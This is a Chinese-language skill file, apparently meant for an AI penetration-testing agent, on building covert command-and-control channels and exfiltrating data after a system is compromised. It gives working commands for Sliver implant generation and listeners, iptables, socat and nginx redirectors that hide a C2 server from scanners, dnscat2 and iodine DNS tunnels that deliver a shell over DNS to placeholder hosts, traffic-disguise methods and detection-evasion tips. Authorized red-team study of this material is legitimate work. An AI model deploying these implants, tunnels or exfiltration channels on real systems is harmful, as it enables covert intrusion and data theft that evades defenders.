---
name: c2-and-exfiltration
description: 通道维持与数据外带——已有稳定执行权要建隐蔽通道时用：Sliver/Havoc 部署、重定向器、流量伪装、DNS/ICMP 外带。
category: tradecraft
layer: technique
tags: [c2, sliver, havoc, redirector, exfil, dns-tunneling, covert-channel]
---

# 技能：C2 基础设施与数据外带

> **加载判据**：这是**后渗透阶段**技能——前置是已经拿到稳定执行权（webshell/命令执行/反弹 shell）。
## 判据：什么时候需要这一层

- 已有命令执行，但**出口受限**（只能出 80/443、DNS 能出、ICMP 能出）
- 目标在内网，需要反向可达的稳定通道
- 已确认数据敏感，需要证明"能带走"而不是"能读到"

## 一、C2 框架选型

| 框架 | 适用 | 要点 |
|---|---|---|
| Sliver | 首选（开源、mTLS/HTTP/DNS/WireGuard 多协议） | 单二进制 `sliver-server`，implant 支持多平台与 shellcode 导出 |
| Havoc | 需要 BOF/复杂注入 | Demon agent，重前端配置；团队协作有坑 |
| 自研 HTTP 通道 | 目标防护严格、只要最小区块 | 万兆不必要；关键是**心跳形状与回传编码**可控 |

```bash
# Sliver：起服务 → 生成 implant → 起监听
./sliver-server                                  # :31337 gRPC
generate --mtls <c2.host>:8888 --os windows --arch amd64 --save /tmp/a.exe
generate --mtls <c2.host>:8888 --format shellcode --save /tmp/a.bin
mtls --lport 8888
# 会话
sessions; use <id>; ls; ps; download <path>; execute -o whoami
```

**形状比工具重要**：默认 profile 的 JA3/TLS 指纹与流量节奏很容易被识别。生产的做法是「重定向器 + 伪装域名 + 正常 TLS 指纹」，见下。

## 二、重定向器（把 C2 藏在中间层）

```bash
# 跳板机上只转发到真实 C2，且只放行指定 UA/路径（扫描器撞不到）
iptables -t nat -A PREROUTING -p tcp --dport 443 -j REDIRECT --to-ports 8443
socat TCP-LISTEN:8443,fork,reuseaddr TCP:<c2.host>:443
```

```nginx
# nginx 反代：路径与 UA 双过滤
location /api/v2/heartbeat {
    if ($http_user_agent !~ "Mozilla/5.0.*Chrome/1[2-9][0-9]") { return 404; }
    proxy_pass https://<c2.host>;
    proxy_ssl_server_name on;
}
```

分级（推荐）：`implant → 边缘重定向器（云 VPS）→ 二级 → C2`。每级独立封堵代价，一级被端不掉全线。

## 三、流量伪装（按目标出口条件选）

| 手法 | 前提 | 现状 |
|---|---|---|
| 域前置 | CDN 仍按 SNI/Host 分流 | 主流云已基本收口，先实测再依赖 |
| DoH/DoT 隧道 | 目标允许出 443 到公共 DoH | 有效，但 DoH 解析本身可能被策略拦 |
| ICMP 隧道 | 目标放行 ICMP echo | `ptunnel`/`hans`，带宽低但穿透好 |
| DNS 隧道 | 有可控域名与权威 NS | 最稳的"最后通道"，见下 |
| HTTP/2 多路复用 | 目标看得到 h2 | 首部顺序与伪头与 h1 规则不同 |
| JA3 伪装 | 需要真实浏览器指纹 | `curl_cffi`/`curl-impersonate` 用真 Chrome ClientHello |

## 四、DNS 隧道（出口只剩 53 时的主通道）

```bash
# dnscat2（交互式 shell over DNS）
ruby dnscat2-server c2.example.com          # 有公网 IP + 域名 NS 指向它
./dnscat2 c2.example.com                    # 被控端
# iodine（IP over DNS，能跑完整 TCP/IP）
iodined -f -c -P pass 10.0.0.1 tunnel.example.com
iodine -f -P pass tunnel.example.com        # 客户端拿到 tun0: 10.0.0.x
```

**判据**：`dig TXT <随机>.c2.example.com` 能收到编码回包，说明 DNS 出网可用；隧道建立后先用一次小文件往返验证，别直接开大流量。

## 五、外带通道与留证

| 通道 | 用法 | 备注 |
|---|---|---|
| HTTPS POST | 分片 + 编码，走已有出网点 | 最常见；用目标业务同域更好 |
| DNS | 子域编码回传（每标签 ≤63 字节） | 慢、稳，适合小数据 |
| ICMP | `ptunnel` | 带宽最低，仅作兜底 |
| 邮件/SMTP | 直连 25/465 | 内网常放行，注意 SPF 不改会被退信 |
| 对象存储 | 已拿到的云凭据写桶 | 见 `../cloud-metadata-and-iam-attacks/SKILL.md` |

**留证口径**：外带成功的证据是「外带前后哈希一致 + 接收端确有其物」，两者都要有；只贴一条 `nc` 回显不算证明。数据要脱敏后进入报告（前 N 行 + 行数 + 哈希），不要把凭据原文写进报告。

## 常见坑

- **通道建起来不等于隐蔽**：默认心跳间隔、固定 UA、`Content-Length` 恒定都是检测特征；改的是这些，不是换框架。
- **重定向器没做过滤**=把 C2 暴露给扫描器，几天内被打标。
- **DNS 隧道被 resolv.conf 缓存**：测试时用权威 NS 直查（`dig @ns1.example.com`），别看本地缓存结果。
- **ICMP 出不去**常被误判成"没有出网"：先分别测 DNS/ICMP/443，再决定通道类型。
- 所有 implant/隧道流量属于对目标系统的实际动作，落地前确认范围与时间窗。

## 相关技能

- 隧道与内网跳板：`../tunneling-and-pivoting/SKILL.md`
- 恶意流量与检测视角：`../traffic-analysis-pcap/SKILL.md`
- Windows 下的载荷落地与免杀：`../windows-evasion-internals/SKILL.md`
